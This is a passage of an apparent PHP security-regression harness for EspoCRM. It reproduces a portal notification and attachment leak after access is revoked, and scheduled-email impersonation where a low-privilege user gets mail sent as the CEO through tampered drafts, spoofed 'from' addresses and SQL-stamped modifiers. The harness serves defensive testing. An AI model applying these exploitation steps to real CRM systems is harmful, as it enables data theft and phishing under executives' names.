                'role' => Attachment::ROLE_ATTACHMENT,
                'parentType' => Note::ENTITY_TYPE,
                'parentId' => $movedTenantNote->getId(),
                'contents' => $portalMovedNoteBytes,
            ],
            [SaveOption::CREATED_BY_ID => $portalUser->getId()],
        );

        // Revoke access: (1) flip Note 2 to isInternal=true with secret post, (2) reassign Case 2 to Tenant Beta.
        $flippedReloaded = $em->getEntityById(Note::ENTITY_TYPE, $flippedInternalNote->getId());
        if ($flippedReloaded === null) {
            throw new RuntimeException('BUG-41 setup failed: flippedInternalNote missing.');
        }
        $flippedReloaded->setMultiple([
            'isInternal' => true,
            'post' => $flippedInternalToken,
        ]);
        $em->saveEntity($flippedReloaded);

        $caseMoveToB->set('accountId', $accountB->getId());
        $em->saveEntity($caseMoveToB);

        // Boot fresh PortalApplication for Portal User A AFTER revocation/reassignment.
        $portalApp = reproBootAuthenticatedPortalApp(
            $applicationParams,
            $portal->getId(),
            'repro_bug41_portal_user',
            $password,
        );
        /** @var Acl $portalAcl */
        $portalAcl = $portalApp->getContainer()->getByClass(Acl::class);
        /** @var EntityManager $portalEm */
        $portalEm = $portalApp->getContainer()->getByClass(EntityManager::class);

        $caseStayAReloaded = $portalEm->getEntityById(CaseObj::ENTITY_TYPE, $caseStayA->getId());
        $caseMoveToBReloaded = $portalEm->getEntityById(CaseObj::ENTITY_TYPE, $caseMoveToB->getId());
        $aclSanityOk = $caseStayAReloaded !== null
            && $caseMoveToBReloaded !== null
            && $portalAcl->checkEntityRead($caseStayAReloaded)
            && !$portalAcl->checkEntityRead($caseMoveToBReloaded);

        // --- Sub-check A (SP-05): Default grouped Notification\RecordService (getNotReadCount + get),
        //     GroupAllService, AND ungrouped RecordService::get() ---
        /** @var User $portalGroupedUser */
        $portalGroupedUser = $portalApp->getContainer()->getByClass(User::class);
        /** @var NotificationRecordService $groupedNotifSvc */
        $groupedNotifSvc = $portalApp->getInjectableFactory()->create(NotificationRecordService::class);
        $subAGroupedUnreadCount = $groupedNotifSvc->getNotReadCount($portalGroupedUser);
        $topGroupedColl = $groupedNotifSvc->get($portalGroupedUser, SearchParams::create()->withMaxSize(50));

        $serializedTopGroupedCards = '';
        $subATopGroupedStayACount = 0;
        foreach ($topGroupedColl->getCollection() as $cardEntity) {
            $serializedTopGroupedCards .= "\n" . json_encode($cardEntity->getValueMap(), JSON_THROW_ON_ERROR);
            if ($cardEntity->get('relatedParentId') === $caseStayA->getId()) {
                $subATopGroupedStayACount = (int) ($cardEntity->get('groupedUnreadCount') ?? 0);
            }
        }
        $subATopGroupedCtrlOk = $subAGroupedUnreadCount >= 1
            && str_contains($serializedTopGroupedCards, $caseStayA->getId())
            && $subATopGroupedStayACount >= 1;
        $subATopGroupedMovedCardLeaked = str_contains($serializedTopGroupedCards, $caseMoveToB->getId())
            || str_contains($serializedTopGroupedCards, 'BUG41 Case Moves To Tenant Beta');
        $subATopGroupedInternalBadgeLeaked = $subATopGroupedStayACount > 1;
        $subAGroupedUnreadLeaked = $subAGroupedUnreadCount > 1;

        /** @var NotificationGroupAllService $groupAllSvc */
        $groupAllSvc = $portalApp->getInjectableFactory()->create(NotificationGroupAllService::class);
        $groupedStayAColl = $groupAllSvc->get(
            Notification::GROUP_TYPE_RECORD,
            Notification::GROUP_TYPE_RECORD . '_' . CaseObj::ENTITY_TYPE . '_' . $caseStayA->getId(),
            SearchParams::create()->withMaxSize(50),
        );
        $serializedGroupedNotifs = '';
        foreach ($groupedStayAColl->getCollection() as $notifEntity) {
            $serializedGroupedNotifs .= "\n" . json_encode($notifEntity->getValueMap(), JSON_THROW_ON_ERROR);
        }

        // Guarded against Forbidden so a valid SP-05 fix throwing Forbidden for moved Case reports FIXED, not ERROR.
        $subAGroupedMovedForbidden = false;
        try {
            $groupedMovedBColl = $groupAllSvc->get(
                Notification::GROUP_TYPE_RECORD,
                Notification::GROUP_TYPE_RECORD . '_' . CaseObj::ENTITY_TYPE . '_' . $caseMoveToB->getId(),
                SearchParams::create()->withMaxSize(50),
            );
            foreach ($groupedMovedBColl->getCollection() as $notifEntity) {
                $serializedGroupedNotifs .= "\n" . json_encode($notifEntity->getValueMap(), JSON_THROW_ON_ERROR);
            }
        } catch (Forbidden) {
            $subAGroupedMovedForbidden = true;
        }

        // Also switch Portal user's Preferences.notificationGrouping=false and test RecordService::get() directly.
        $portalPrefs = $em->getEntityById(Preferences::ENTITY_TYPE, $portalUser->getId());
        if (!$portalPrefs instanceof Preferences) {
            throw new RuntimeException('BUG-41 setup failed: Portal user Preferences missing.');
        }
        $portalPrefs->set('notificationGrouping', false);
        $em->saveEntity($portalPrefs);

        $portalUngroupedApp = reproBootAuthenticatedPortalApp(
            $applicationParams,
            $portal->getId(),
            'repro_bug41_portal_user',
            $password,
        );
        /** @var User $portalUngroupedUser */
        $portalUngroupedUser = $portalUngroupedApp->getContainer()->getByClass(User::class);
        /** @var NotificationRecordService $notifService */
        $notifService = $portalUngroupedApp->getInjectableFactory()->create(NotificationRecordService::class);
        $notifCollection = $notifService->get($portalUngroupedUser, SearchParams::create()->withMaxSize(50));

        $serializedUngroupedNotifs = '';
        foreach ($notifCollection->getCollection() as $notifEntity) {
            $serializedUngroupedNotifs .= "\n" . json_encode($notifEntity->getValueMap(), JSON_THROW_ON_ERROR);
        }

        $subAGroupedFlippedLeaked = str_contains($serializedGroupedNotifs, $flippedInternalToken);
        $subAGroupedMovedLeaked = str_contains($serializedGroupedNotifs, $movedTenantToken);
        $subAUngroupedFlippedLeaked = str_contains($serializedUngroupedNotifs, $flippedInternalToken);
        $subAUngroupedMovedLeaked = str_contains($serializedUngroupedNotifs, $movedTenantToken);

        $subACtrlPublicReturned = $subATopGroupedCtrlOk
            && str_contains($serializedGroupedNotifs, $ctrlPublicToken)
            && str_contains($serializedUngroupedNotifs, $ctrlPublicToken);
        $subAFlippedInternalLeaked = $subAGroupedFlippedLeaked
            || $subAUngroupedFlippedLeaked
            || $subATopGroupedInternalBadgeLeaked;
        $subAMovedTenantLeaked = $subAGroupedMovedLeaked
            || $subAUngroupedMovedLeaked
            || $subATopGroupedMovedCardLeaked
            || $subAGroupedUnreadLeaked;

        // --- Sub-check B (SP-07): AclPortal\Attachment\AccessChecker + EntryPoints\Download ---
        $tryDownload = static function (string $attId) use ($portalApp, $portalAcl, $portalEm): array {
            $attEntity = $portalEm->getEntityById(Attachment::ENTITY_TYPE, $attId);
            $aclCanRead = $attEntity !== null && $portalAcl->checkEntityRead($attEntity);

            $psrReq = (new ServerRequestFactory())
                ->createServerRequest('GET', '/')
                ->withQueryParams([
                    'entryPoint' => 'download',
                    'id' => $attId,
                ]);
            $req = new RequestWrapper($psrReq);
            $resp = new ResponseWrapper(new Response());
            /** @var Download $ep */
            $ep = $portalApp->getInjectableFactory()->create(Download::class);
            try {
                $ep->run($req, $resp);
                $bodyStream = $resp->getBody();
                $bodyStream->rewind();

                return [
                    'aclCanRead' => $aclCanRead,
                    'downloaded' => true,
                    'body' => $bodyStream->getContents(),
                ];
            } catch (Forbidden) {
                return [
                    'aclCanRead' => $aclCanRead,
                    'downloaded' => false,
                    'body' => '',
                ];
            }
        };

        $dlCtrlReadable = $tryDownload($controlReadableAtt->getId());
        $dlCtrlAdminMoved = $tryDownload($controlAdminAttMovedCase->getId());
        $dlPortalMovedCase = $tryDownload($portalAttMovedCase->getId());
        $dlPortalMovedNote = $tryDownload($portalAttMovedNote->getId());

        $subBCtrlReadableOk = $dlCtrlReadable['aclCanRead']
            && $dlCtrlReadable['downloaded']
            && str_contains($dlCtrlReadable['body'], $ctrlReadableBytes);
        $subBCtrlAdminMovedBlockedOk = !$dlCtrlAdminMoved['aclCanRead'] && !$dlCtrlAdminMoved['downloaded'];
        $subBPortalMovedCaseLeaked = $dlPortalMovedCase['aclCanRead']
            || $dlPortalMovedCase['downloaded']
            || str_contains($dlPortalMovedCase['body'], $portalMovedCaseBytes);
        $subBPortalMovedNoteLeaked = $dlPortalMovedNote['aclCanRead']
            || $dlPortalMovedNote['downloaded']
            || str_contains($dlPortalMovedNote['body'], $portalMovedNoteBytes);
    } finally {
        reproRunCleanupSteps(
            static function () use ($em, $caseMoveToB): void {
                $em->getSqlExecutor()->execute(
                    "DELETE FROM job WHERE class_name = 'Espo\\\\Tools\\\\Stream\\\\Jobs\\\\ControlFollowers'"
                    . " AND status = 'Pending' AND data LIKE '%{$caseMoveToB->getId()}%'"
                );
            },
            static function () use ($em, $seededNoteIds): void {
                if ($seededNoteIds !== []) {
                    $quotedClean = implode("','", $seededNoteIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE notification SET `read` = 1 WHERE related_id IN ('{$quotedClean}')"
                    );
                }
            },
        );
    }

    $controlsOk = $setupNotifsOk
        && $aclSanityOk
        && $subACtrlPublicReturned
        && $subBCtrlReadableOk
        && $subBCtrlAdminMovedBlockedOk;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif (
        $subAFlippedInternalLeaked
        || $subAMovedTenantLeaked
        || $subBPortalMovedCaseLeaked
        || $subBPortalMovedNoteLeaked
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_41_ID,
        'status' => $status,
        'expected' => 'Portal Notification list returns readable public Case Note (positive control) while '
            . 'filtering out Notes flipped to isInternal=true and Notes on Cases moved to another tenant; '
            . 'Portal Download allows readable Tenant A Attachment (positive control) and blocks Admin Attachment '
            . 'on moved Case (sanity), AND blocks Portal-created Attachments on moved Case and moved Case Note.',
        'actual' => sprintf(
            'ctrls(notifs=%s,acl=%s,pubNotif=%s,attRead=%s,adminMovedBlk=%s); '
            . 'SP05[topGrouped(unread=%d,stayACardUnread=%d,movedCardLeak=%s),flippedInternalLeak=%s,movedTenantLeak=%s]; '
            . 'SP07[portalMovedCaseLeak=%s(acl=%s,dl=%s),portalMovedNoteLeak=%s(acl=%s,dl=%s)].',
            $setupNotifsOk ? 'YES' : 'NO',
            $aclSanityOk ? 'YES' : 'NO',
            $subACtrlPublicReturned ? 'YES' : 'NO',
            $subBCtrlReadableOk ? 'YES' : 'NO',
            $subBCtrlAdminMovedBlockedOk ? 'YES' : 'NO',
            $subAGroupedUnreadCount,
            $subATopGroupedStayACount,
            $subATopGroupedMovedCardLeaked ? 'YES' : 'NO',
            $subAFlippedInternalLeaked ? 'YES' : 'NO',
            $subAMovedTenantLeaked ? 'YES' : 'NO',
            $subBPortalMovedCaseLeaked ? 'YES' : 'NO',
            $dlPortalMovedCase['aclCanRead'] ? 'YES' : 'NO',
            $dlPortalMovedCase['downloaded'] ? 'YES' : 'NO',
            $subBPortalMovedNoteLeaked ? 'YES' : 'NO',
            $dlPortalMovedNote['aclCanRead'] ? 'YES' : 'NO',
            $dlPortalMovedNote['downloaded'] ? 'YES' : 'NO',
        ),
        'evidence' => [
            'setupNotifsOk' => $setupNotifsOk,
            'aclSanityOk' => $aclSanityOk,
            'subACtrlPublicReturned' => $subACtrlPublicReturned,
            'subATopGroupedCtrlOk' => $subATopGroupedCtrlOk,
            'subATopGroupedStayACount' => $subATopGroupedStayACount,
            'subATopGroupedInternalBadgeLeaked' => $subATopGroupedInternalBadgeLeaked,
            'subATopGroupedMovedCardLeaked' => $subATopGroupedMovedCardLeaked,
            'subAGroupedUnreadCount' => $subAGroupedUnreadCount,
            'subAGroupedUnreadLeaked' => $subAGroupedUnreadLeaked,
            'subAGroupedMovedForbidden' => $subAGroupedMovedForbidden,
            'subAGroupedFlippedLeaked' => $subAGroupedFlippedLeaked,
            'subAGroupedMovedLeaked' => $subAGroupedMovedLeaked,
            'subAUngroupedFlippedLeaked' => $subAUngroupedFlippedLeaked,
            'subAUngroupedMovedLeaked' => $subAUngroupedMovedLeaked,
            'subAFlippedInternalLeaked' => $subAFlippedInternalLeaked,
            'subAMovedTenantLeaked' => $subAMovedTenantLeaked,
            'subBCtrlReadableOk' => $subBCtrlReadableOk,
            'subBCtrlAdminMovedBlockedOk' => $subBCtrlAdminMovedBlockedOk,
            'subBPortalMovedCaseLeaked' => $subBPortalMovedCaseLeaked,
            'subBPortalMovedNoteLeaked' => $subBPortalMovedNoteLeaked,
            'dlPortalMovedCaseAcl' => $dlPortalMovedCase['aclCanRead'],
            'dlPortalMovedCaseDownloaded' => $dlPortalMovedCase['downloaded'],
            'dlPortalMovedNoteAcl' => $dlPortalMovedNote['aclCanRead'],
            'dlPortalMovedNoteDownloaded' => $dlPortalMovedNote['downloaded'],
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-42 (QA-RESIDUAL-01):
 *   A. `CheckFromAddress` skips unchanged `from` on update, letting a team user with `Email create=no,
 *      edit=team` tamper an Admin's unscheduled Draft (`to`/`name`/`body`/`sendAt`) without triggering `from`
 *      validation, and `SendScheduledEmails::getUser()` always sends as `createdBy` rather than the non-system
 *      `modifiedBy` who scheduled it — impersonating the Admin's personal SMTP account.
 *   B. Independently of `CheckFromAddress`, a pre-existing scheduled Draft owned by Admin whose `modifiedById`
 *      is a low-privilege user (`Email create=no`) is still sent under Admin's SMTP credentials by
 *      `SendScheduledEmails::getUser()`.
 *   C. `SendService::send()` under `outboundEmailIsShared = true` permits a regular user (`Email create=yes`)
 *      to send mail with an unauthorized `from` address (CEO's address) over the shared system SMTP instead
 *      of throwing `Forbidden` and reverting `status` to `Draft`.
 *   D. `SendScheduledEmails::getUser()` falls back to `createdById` (CEO Admin) when `modifiedById` points to
 *      a soft-deleted regular user (`withDeleted()` check missing), delivering the tampered draft as Admin.
 *
 * @return array<string, mixed>
 */
function runBug42ScheduledEmailImpersonationBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_42_ID];
    $password = 'Bug42Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $restoreConfig = reproSetTempConfig($setupApp, [
        'outboundEmailIsShared' => false,
    ]);
    $restoreSharedSmtp = null;

    $ceoEmailAccountId = null;
    $draftIds = [];

    try {
        $sharedTeam = $em->createEntity(Team::ENTITY_TYPE, ['name' => 'BUG42 Shared Team']);

        /** @var User $ceoAdmin */
        $ceoAdmin = $em->createEntity(User::ENTITY_TYPE, [
            User::FIELD_USER_NAME => 'repro_bug42_ceo',
            'firstName' => 'Bug42',
            'lastName' => 'CeoAdmin',
            User::FIELD_PASSWORD => $passwordHash->hash($password),
            User::FIELD_TYPE => User::TYPE_ADMIN,
            User::FIELD_IS_ACTIVE => true,
            'emailAddress' => 'bug42-ceo-admin@example.com',
            'teamsIds' => [$sharedTeam->getId()],
        ]);

        $ceoEmailAccount = $em->createEntity(EmailAccount::ENTITY_TYPE, [
            'name' => 'BUG42 CEO Personal SMTP',
            'emailAddress' => 'bug42-ceo-admin@example.com',
            'assignedUserId' => $ceoAdmin->getId(),
            'status' => EmailAccount::STATUS_ACTIVE,
            'useSmtp' => true,
            'smtpHost' => '127.0.0.1',
            'smtpPort' => 2525,
            'smtpAuth' => false,
            'smtpSecurity' => '',
            'useImap' => false,
        ]);
        $ceoEmailAccountId = $ceoEmailAccount->getId();

        $attacker = reproCreateRegularUserWithRole($setupApp, 'repro_bug42_attacker', $password, [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_READ => Table::LEVEL_TEAM,
                Table::ACTION_EDIT => Table::LEVEL_TEAM,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ]);
        $attacker->set('teamsIds', [$sharedTeam->getId()]);
        $em->saveEntity($attacker);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($attacker);

        // Vector D actor: regular user with Email create=yes who is subsequently soft-deleted.
        $deletedModUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug42_deleted_mod', $password, [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_TEAM,
                Table::ACTION_EDIT => Table::LEVEL_TEAM,
            ],
        ]);
        $deletedModUser->set('teamsIds', [$sharedTeam->getId()]);
        $em->saveEntity($deletedModUser);
        $deletedModUserId = $deletedModUser->getId();
        $em->removeEntity($deletedModUser);

        // Vector C actor: active regular user with Email create=yes (owns only their own address, NOT CEO's).
        $sharedAttacker = reproCreateRegularUserWithRole($setupApp, 'repro_bug42_shared_sender', $password, [
            Email::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
            ],
        ]);
        $sharedAttacker->set('emailAddress', 'bug42-shared-attacker@example.com');
        $em->saveEntity($sharedAttacker);
        $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($sharedAttacker);

        $futureSendAt = (new DateTimeImmutable('+10 minutes', new DateTimeZone('UTC')))->format('Y-m-d H:i:s');
        $pastSendAt = (new DateTimeImmutable('-2 minutes', new DateTimeZone('UTC')))->format('Y-m-d H:i:s');

        $ceoApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug42_ceo', $password);
        /** @var ServiceContainer $ceoServices */
        $ceoServices = $ceoApp->getContainer()->get('recordServiceContainer');
        $ceoEmailSvc = $ceoServices->get(Email::ENTITY_TYPE);

        // Positive control: CEO's own scheduled Draft MUST deliver via CEO's personal SMTP.
        $ctrlSubject = 'BUG42_CEO_CTRL_SUBJECT';
        $ceoCtrlDraft = $ceoEmailSvc->create((object) [
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug42-ceo-admin@example.com',
            'to' => 'bug42-ctrl-dest@example.com',
            'name' => $ctrlSubject,
            'body' => 'BUG42_CEO_CTRL_BODY',
            'isHtml' => false,
            'teamsIds' => [$sharedTeam->getId()],
            'sendAt' => $futureSendAt,
        ], CreateParams::create())->getEntity();

        // Vector A draft: CEO's unscheduled Draft that attacker attempts to tamper & schedule via API update.
        $ceoVictimDraft = $ceoEmailSvc->create((object) [
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug42-ceo-admin@example.com',
            'to' => 'bug42-orig@example.com',
            'name' => 'BUG42 Original Unscheduled Draft',
            'body' => 'Harmless original draft.',
            'isHtml' => false,
            'teamsIds' => [$sharedTeam->getId()],
        ], CreateParams::create())->getEntity();

        // Vector B draft: Tests SendScheduledEmails::getUser() independently of CheckFromAddress
        // (created by CEO, modified_by_id stamped as low-priv attacker with Email create=no, due send_at).
        $directSubject = 'BUG42_DIRECT_MODIFIED_BY_IMPERSONATION';
        $ceoDirectDraft = $ceoEmailSvc->create((object) [
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug42-ceo-admin@example.com',
            'to' => 'bug42-direct-victim@example.com',
            'name' => $directSubject,
            'body' => 'BUG42_DIRECT_MODIFIED_BY_BODY',
            'isHtml' => false,
            'teamsIds' => [$sharedTeam->getId()],
            'sendAt' => $futureSendAt,
        ], CreateParams::create())->getEntity();

        // Vector D draft: Tests SendScheduledEmails::getUser() deleted human modifier fallback
        // (created by CEO, modified_by_id stamped to soft-deleted user, due send_at).
        $deletedModSubject = 'BUG42_DELETED_MODBY_IMPERSONATION';
        $ceoDeletedModDraft = $ceoEmailSvc->create((object) [
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug42-ceo-admin@example.com',
            'to' => 'bug42-delmod-victim@example.com',
            'name' => $deletedModSubject,
            'body' => 'BUG42_DELETED_MODBY_BODY',
            'isHtml' => false,
            'teamsIds' => [$sharedTeam->getId()],
            'sendAt' => $futureSendAt,
        ], CreateParams::create())->getEntity();

        $draftIds = [
            $ceoCtrlDraft->getId(),
            $ceoVictimDraft->getId(),
            $ceoDirectDraft->getId(),
            $ceoDeletedModDraft->getId(),
        ];

        // Vector A: Attacker with Email create=no, edit=team tampers with CEO's draft without modifying `from`.
        $attackerApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug42_attacker', $password);
        /** @var ServiceContainer $attackerServices */
        $attackerServices = $attackerApp->getContainer()->get('recordServiceContainer');
        $attackerEmailSvc = $attackerServices->get(Email::ENTITY_TYPE);

        $impersonatedSubject = 'BUG42_IMPERSONATED_WIRE_TRANSFER';
        $attackerUpdateBlocked = false;
        try {
            $attackerEmailSvc->update($ceoVictimDraft->getId(), (object) [
                'to' => 'bug42-phish-victim@example.com',
                'name' => $impersonatedSubject,
                'body' => 'BUG42_IMPERSONATED_BODY',
                'sendAt' => $futureSendAt,
            ], UpdateParams::create());
        } catch (Forbidden) {
            $attackerUpdateBlocked = true;
        }

        // Backdate send_at on scheduled drafts and stamp Vector B & Vector D modified_by_id.
        $quotedDraftIds = implode("','", $draftIds);
        $em->getSqlExecutor()->execute(
            "UPDATE email SET send_at = '{$pastSendAt}' WHERE id IN ('{$quotedDraftIds}') AND send_at IS NOT NULL"
        );
        $em->getSqlExecutor()->execute(
            "UPDATE email SET modified_by_id = '{$attacker->getId()}' WHERE id = '{$ceoDirectDraft->getId()}'"
        );
        $em->getSqlExecutor()->execute(
            "UPDATE email SET modified_by_id = '{$deletedModUserId}' WHERE id = '{$ceoDeletedModDraft->getId()}'"
        );

        $smtpCapture = reproCreateSmtpCapture($applicationParams);
        $cronApp = new Application($smtpCapture['params']);
        $cronApp->setupSystemUser();
        /** @var SendScheduledEmails $schedJob */
        $schedJob = $cronApp->getInjectableFactory()->create(SendScheduledEmails::class);
        $schedJob->run();

        $deliveries = ($smtpCapture['getDeliveries'])();
        $ctrlDelivered = false;
        $v1ImpersonatedDelivered = false;
        $v2DirectModByDelivered = false;
        $v4DeletedModByDelivered = false;
        foreach ($deliveries as $mail) {
            if (
                in_array('bug42-ctrl-dest@example.com', $mail['to'], true)
                && in_array('bug42-ceo-admin@example.com', $mail['from'], true)
                && str_contains($mail['subject'], $ctrlSubject)
            ) {
                $ctrlDelivered = true;
            }
            if (
                in_array('bug42-phish-victim@example.com', $mail['to'], true)
                && str_contains($mail['subject'], $impersonatedSubject)
            ) {
                $v1ImpersonatedDelivered = true;
            }
            if (
                in_array('bug42-direct-victim@example.com', $mail['to'], true)
                && str_contains($mail['subject'], $directSubject)
            ) {
                $v2DirectModByDelivered = true;
            }
            if (
                in_array('bug42-delmod-victim@example.com', $mail['to'], true)
                && str_contains($mail['subject'], $deletedModSubject)
            ) {
                $v4DeletedModByDelivered = true;
            }
        }

        // Vector C: Shared system SMTP SendService::send() unauthorized `from` spoofing + shared positive control.
        $restoreSharedSmtp = reproEnableTempSystemSmtp($setupApp, 'bug42-system@example.com');
        $sharedCapture = reproCreateSmtpCapture($applicationParams);
        $sharedApp = reproBootAuthenticatedApp($sharedCapture['params'], 'repro_bug42_shared_sender', $password);
        /** @var EntityManager $sharedEm */
        $sharedEm = $sharedApp->getContainer()->getByClass(EntityManager::class);
        /** @var User $sharedSessionUser */
        $sharedSessionUser = $sharedApp->getContainer()->getByClass(User::class);
        /** @var EmailSendService $sharedSendSvc */
        $sharedSendSvc = $sharedApp->getInjectableFactory()->create(EmailSendService::class);

        // Positive control for shared system SMTP: regular user sending from shared system address MUST succeed.
        $sharedCtrlSubject = 'BUG42_SHARED_SMTP_CTRL';
        /** @var Email $sharedCtrlEmail */
        $sharedCtrlEmail = $sharedEm->createEntity(Email::ENTITY_TYPE, [
            'status' => Email::STATUS_SENDING,
            'from' => 'bug42-system@example.com',
            'to' => 'bug42-shared-ctrl@example.com',
            'name' => $sharedCtrlSubject,
            'body' => 'Authorized shared system outbound email.',
            'isHtml' => false,
            'assignedUserId' => $sharedAttacker->getId(),
        ]);
        $sharedSendSvc->send($sharedCtrlEmail, $sharedSessionUser);

        // Attack: regular user invoking SendService::send() with CEO's unauthorized `from` under shared SMTP.
        $sharedSpoofSubject = 'BUG42_SHARED_SMTP_SPOOF';
        /** @var Email $sharedSpoofEmail */
        $sharedSpoofEmail = $sharedEm->createEntity(Email::ENTITY_TYPE, [
            'status' => Email::STATUS_SENDING,
            'from' => 'bug42-ceo-admin@example.com',
            'to' => 'bug42-shared-spoof-victim@example.com',
            'name' => $sharedSpoofSubject,
            'body' => 'Spoofed via shared system SMTP.',
            'isHtml' => false,
            'assignedUserId' => $sharedAttacker->getId(),
        ]);
        $v3SharedSmtpBlocked = false;
        try {
            $sharedSendSvc->send($sharedSpoofEmail, $sharedSessionUser);
        } catch (Throwable $sharedSendErr) {
            if ($sharedSendErr instanceof Forbidden) {
                $v3SharedSmtpBlocked = true;
            } else {
                throw $sharedSendErr;
            }
        }
        $sharedSpoofAfter = $em->getEntityById(Email::ENTITY_TYPE, $sharedSpoofEmail->getId());
        $v3SpoofStatusAfter = $sharedSpoofAfter !== null ? (string) ($sharedSpoofAfter->get('status') ?? '') : '';
        $v3SpoofRevertedToDraft = $v3SpoofStatusAfter === Email::STATUS_DRAFT;

        $v3SharedCtrlDelivered = false;
        $v3SharedSmtpSpoofDelivered = false;
        foreach (($sharedCapture['getDeliveries'])() as $mail) {
            if (
                in_array('bug42-shared-ctrl@example.com', $mail['to'], true)
                && in_array('bug42-system@example.com', $mail['from'], true)
                && str_contains($mail['subject'], $sharedCtrlSubject)
            ) {
                $v3SharedCtrlDelivered = true;
            }
            if (
                in_array('bug42-shared-spoof-victim@example.com', $mail['to'], true)
                && str_contains($mail['subject'], $sharedSpoofSubject)
            ) {
                $v3SharedSmtpSpoofDelivered = true;
            }
        }
    } finally {
        reproRunCleanupSteps(
            static function () use ($restoreSharedSmtp): void {
                if ($restoreSharedSmtp !== null) {
                    $restoreSharedSmtp();
                }
            },
            $restoreConfig,
            static function () use ($em, $draftIds): void {
                if ($draftIds !== []) {
                    $quotedClean = implode("','", $draftIds);
                    $em->getSqlExecutor()->execute(
                        "UPDATE email SET send_at = NULL WHERE id IN ('{$quotedClean}') AND status = 'Draft'"
                    );
                }
            },
            static function () use ($em, $ceoEmailAccountId): void {
                if ($ceoEmailAccountId !== null) {
                    $loadedEa = $em->getEntityById(EmailAccount::ENTITY_TYPE, $ceoEmailAccountId);
                    if ($loadedEa !== null) {
                        $em->removeEntity($loadedEa);
                    }
                }
            },
        );
    }

    if (!$ctrlDelivered || !$v3SharedCtrlDelivered) {
        $status = 'ERROR';
    } elseif (
        !$attackerUpdateBlocked
        || $v1ImpersonatedDelivered
        || $v2DirectModByDelivered
        || !$v3SharedSmtpBlocked
        || $v3SharedSmtpSpoofDelivered
        || !$v3SpoofRevertedToDraft
        || $v4DeletedModByDelivered
    ) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_42_ID,
        'status' => $status,
        'expected' => 'CEO scheduled Draft and authorized shared-system email deliver (positive controls); '
            . 'CheckFromAddress blocks attacker tampering/scheduling CEO Draft, SendScheduledEmails::getUser() '
            . 'blocks both unauthorized and soft-deleted human modifiedById without falling back to createdById, '
            . 'AND SendService::send() blocks unauthorized `from` over shared system SMTP and reverts to Draft.',
        'actual' => sprintf(
            'ctrls(ceoMail=%s, sharedCtrl=%s); v1Tamper[updateBlocked=%s, sent=%s]; '
            . 'v2DirectModBy[sent=%s]; v3SharedSmtp[blocked=%s, sent=%s, statusAfter=%s]; '
            . 'v4DeletedModBy[sent=%s].',
            $ctrlDelivered ? 'YES' : 'NO',
            $v3SharedCtrlDelivered ? 'YES' : 'NO',
            $attackerUpdateBlocked ? 'YES' : 'NO',
            $v1ImpersonatedDelivered ? 'YES' : 'NO',
            $v2DirectModByDelivered ? 'YES' : 'NO',
            $v3SharedSmtpBlocked ? 'YES' : 'NO',
            $v3SharedSmtpSpoofDelivered ? 'YES' : 'NO',
            $v3SpoofStatusAfter,
            $v4DeletedModByDelivered ? 'YES' : 'NO',
        ),
        'evidence' => [
            'ctrlDelivered' => $ctrlDelivered,
            'v3SharedCtrlDelivered' => $v3SharedCtrlDelivered,
            'attackerUpdateBlocked' => $attackerUpdateBlocked,
            'v1ImpersonatedDelivered' => $v1ImpersonatedDelivered,
            'v2DirectModByDelivered' => $v2DirectModByDelivered,
            'v3SharedSmtpBlocked' => $v3SharedSmtpBlocked,
            'v3SharedSmtpSpoofDelivered' => $v3SharedSmtpSpoofDelivered,
            'v3SpoofStatusAfter' => $v3SpoofStatusAfter,
            'v3SpoofRevertedToDraft' => $v3SpoofRevertedToDraft,
            'v4DeletedModByDelivered' => $v4DeletedModByDelivered,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-43 (CURRENCY-01): Three silent currency-conversion data-corruption bugs:
 *   B1: `Converter::convertAmount()` casts float rate `0.00004` to `'4.0E-5'`, causing unhandled `ValueError`
 *       in `bcdiv` when converting USD -> VND (requires `ext-bcmath`).
 *   B2: Both `ConvertCurrency::getRatesFromData()` and duplicate `MassConvertCurrency::getRatesFromData()`
 *       accept negative (`-2.0`) and zero (`0.0`) rates, silently persisting `-50.0 EUR` or throwing
 *       unhandled `DivisionByZeroError`/`ValueError` instead of `BadRequest`.
 *   B3: `MassConvertCurrency::process()` catches `Conflict` without `continue;`, saving partially mutated
 *       currency fields and inflating converted count (verified on a 2-record batch `[conflict, valid]` with
 *       a delegating decorator wrapping the real `EntityConverterFactory` so a buggy `break;` cannot pass).
 *
 * @return array<string, mixed>
 */
function runBug43CurrencyConvertScientificNegativeAndMassContinue(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_43_ID];

    /** @phpstan-ignore function.alreadyNarrowedType */
    if (!extension_loaded('bcmath') || !function_exists('bcdiv') || !function_exists('bcmul')) {
        return [
            'bugId' => BUG_43_ID,
            'status' => 'ERROR',
            'expected' => 'PHP ext-bcmath (bcdiv/bcmul) must be enabled to run BUG-43 currency radar; '
